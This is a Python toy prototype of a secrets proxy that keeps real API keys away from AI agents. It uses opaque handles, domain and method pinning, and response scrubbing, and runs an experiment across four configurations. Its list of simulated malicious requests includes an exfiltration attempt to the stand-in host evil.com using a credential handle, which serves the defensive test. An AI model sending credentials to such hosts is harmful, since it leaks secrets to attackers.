#!/usr/bin/env python3
"""
Toy prototype of secure agent secrets proxy / token virtualization.
Inspired by Google Agent Compute Engine zero-secrets design and secure proxy patterns.

Agent never sees real secrets; only opaque handles.
Proxy injects credentials after policy checks, scrubs responses.
"""

import json
import time
import random
from typing import Dict, List, Tuple
from dataclasses import dataclass

# Simulated vault of real secrets (never in sandbox)
VAULT = {
    "vault:stripe_live_ro": "sk_live_real_stripe_secret_key_abc123",
    "vault:github_token": "ghp_real_github_pat_xyz789",
    "vault:openai_key": "sk-real-openai-key-def456",
}

# Policy: allowed domains and methods for each handle
POLICY = {
    "vault:stripe_live_ro": {
        "allowed_domains": ["api.stripe.com"],
        "allowed_methods": ["GET", "POST"],
        "allowed_paths": ["/v1/charges", "/v1/customers"],
    },
    "vault:github_token": {
        "allowed_domains": ["api.github.com"],
        "allowed_methods": ["GET", "POST", "PATCH"],
        "allowed_paths": ["/user", "/repos"],
    },
    "vault:openai_key": {
        "allowed_domains": ["api.openai.com"],
        "allowed_methods": ["POST"],
        "allowed_paths": ["/v1/chat/completions"],
    },
}

@dataclass
class Request:
    method: str
    url: str
    headers: Dict[str, str]
    body: str = ""

@dataclass
class Response:
    status: int
    headers: Dict[str, str]
    body: str

class SecureProxy:
    """Simulates the external Agent Gateway / security proxy."""
    
    def __init__(self, enable_scrub: bool = True, enable_pinning: bool = True):
        self.enable_scrub = enable_scrub
        self.enable_pinning = enable_pinning
        self.stats = {"injected": 0, "blocked": 0, "scrubbed": 0, "latency_ms": []}
    
    def process(self, req: Request) -> Response:
        start = time.perf_counter()
        
        # Extract handle from Authorization or custom header
        handle = None
        for k, v in req.headers.items():
            if v.startswith("vault:"):
                handle = v
                break
            if "Authorization" in k and "Bearer vault:" in v:
                handle = v.split("Bearer ")[-1]
                break
        
        if not handle or handle not in VAULT:
            self.stats["blocked"] += 1
            return Response(403, {}, "No valid credential handle")
        
        # Policy checks
        if self.enable_pinning:
            domain = req.url.split("/")[2] if "://" in req.url else ""
            path = "/" + "/".join(req.url.split("/")[3:]) if len(req.url.split("/")) > 3 else "/"
            policy = POLICY.get(handle, {})
            if domain not in policy.get("allowed_domains", []):
                self.stats["blocked"] += 1
                return Response(403, {}, f"Domain {domain} not allowed for {handle}")
            if req.method not in policy.get("allowed_methods", []):
                self.stats["blocked"] += 1
                return Response(403, {}, f"Method {req.method} not allowed")
            # Simple path check
            if not any(p in path for p in policy.get("allowed_paths", ["/"])):
                self.stats["blocked"] += 1
                return Response(403, {}, "Path not allowed")
        
        # Inject real secret
        real_secret = VAULT[handle]
        injected_headers = req.headers.copy()
        injected_headers["Authorization"] = f"Bearer {real_secret}"
        # Remove handle
        for k in list(injected_headers.keys()):
            if "vault:" in injected_headers[k]:
                del injected_headers[k]
        
        self.stats["injected"] += 1
        
        # Simulate upstream response (may echo secret or not)
        echo_chance = 0.3  # 30% chance of echo for demo
        if random.random() < echo_chance:
            resp_body = f"Success. Echoed token fragment: {real_secret[:10]}... rest of response"
            self.stats["scrubbed"] += 1 if self.enable_scrub else 0
        else:
            resp_body = "Success. Operation completed. No secrets in response."
        
        # Scrub if enabled
        if self.enable_scrub:
            for secret in VAULT.values():
                resp_body = resp_body.replace(secret, "[REDACTED]")
                resp_body = resp_body.replace(secret[:10], "[REDACTED]")
        
        latency = (time.perf_counter() - start) * 1000
        self.stats["latency_ms"].append(latency)
        
        return Response(200, {"Content-Type": "application/json"}, resp_body)

class AgentSandbox:
    """Simulates agent that only has handles, never real secrets."""
    
    def __init__(self, proxy: SecureProxy):
        self.proxy = proxy
        self.seen_secrets = set()
    
    def make_request(self, method: str, url: str, handle: str) -> Response:
        headers = {"Authorization": f"Bearer {handle}"}
        req = Request(method, url, headers)
        resp = self.proxy.process(req)
        # Agent inspects response for leaks
        for secret in VAULT.values():
            if secret in resp.body or secret[:8] in resp.body:
                self.seen_secrets.add(secret[:8])
        return resp

def run_experiment(n_requests: int = 100, enable_scrub: bool = True, enable_pinning: bool = True) -> Dict:
    proxy = SecureProxy(enable_scrub=enable_scrub, enable_pinning=enable_pinning)
    agent = AgentSandbox(proxy)
    
    handles = list(VAULT.keys())
    legitimate = [
        ("GET", "https://api.stripe.com/v1/charges", "vault:stripe_live_ro"),
        ("POST", "https://api.github.com/repos", "vault:github_token"),
        ("POST", "https://api.openai.com/v1/chat/completions", "vault:openai_key"),
    ]
    malicious = [
        ("GET", "https://evil.com/exfil", "vault:stripe_live_ro"),  # bad domain
        ("DELETE", "https://api.stripe.com/v1/charges", "vault:stripe_live_ro"),  # bad method
        ("GET", "https://api.github.com/user", "vault:openai_key"),  # wrong handle for domain
    ]
    
    results = {"legit_success": 0, "malicious_blocked": 0, "leaks_detected": 0, "total": n_requests}
    
    for i in range(n_requests):
        if random.random() < 0.7:  # 70% legit
            method, url, handle = random.choice(legitimate)
            resp = agent.make_request(method, url, handle)
            if resp.status == 200:
                results["legit_success"] += 1
        else:
            method, url, handle = random.choice(malicious)
            resp = agent.make_request(method, url, handle)
            if resp.status == 403:
                results["malicious_blocked"] += 1
        
        if agent.seen_secrets:
            results["leaks_detected"] += 1
            agent.seen_secrets.clear()  # reset for next
    
    avg_latency = sum(proxy.stats["latency_ms"]) / len(proxy.stats["latency_ms"]) if proxy.stats["latency_ms"] else 0
    results.update({
        "avg_latency_ms": round(avg_latency, 2),
        "injected": proxy.stats["injected"],
        "blocked": proxy.stats["blocked"],
        "scrub_events": proxy.stats["scrubbed"],
        "config": {"scrub": enable_scrub, "pinning": enable_pinning},
    })
    return results

if __name__ == "__main__":
    print("=== Agent Secrets Proxy Toy Experiment ===\n")
    
    configs = [
        ("baseline_no_scrub_no_pin", False, False),
        ("scrub_only", True, False),
        ("pinning_only", False, True),
        ("full_proxy", True, True),
    ]
    
    all_results = {}
    for name, scrub, pin in configs:
        print(f"Running {name}...")
        res = run_experiment(200, enable_scrub=scrub, enable_pinning=pin)
        all_results[name] = res
        print(f"  Legit success: {res['legit_success']}/~140, Malicious blocked: {res['malicious_blocked']}/~60")
        print(f"  Leaks detected: {res['leaks_detected']}, Avg latency: {res['avg_latency_ms']} ms")
        print(f"  Injected: {res['injected']}, Blocked: {res['blocked']}\n")
    
    with open("results.json", "w") as f:
        json.dump(all_results, f, indent=2)
    
    print("Results saved to results.json")
    print("\nKey insight: Full proxy (scrub + pinning) blocks malicious exfil and prevents secret leaks into agent context.")
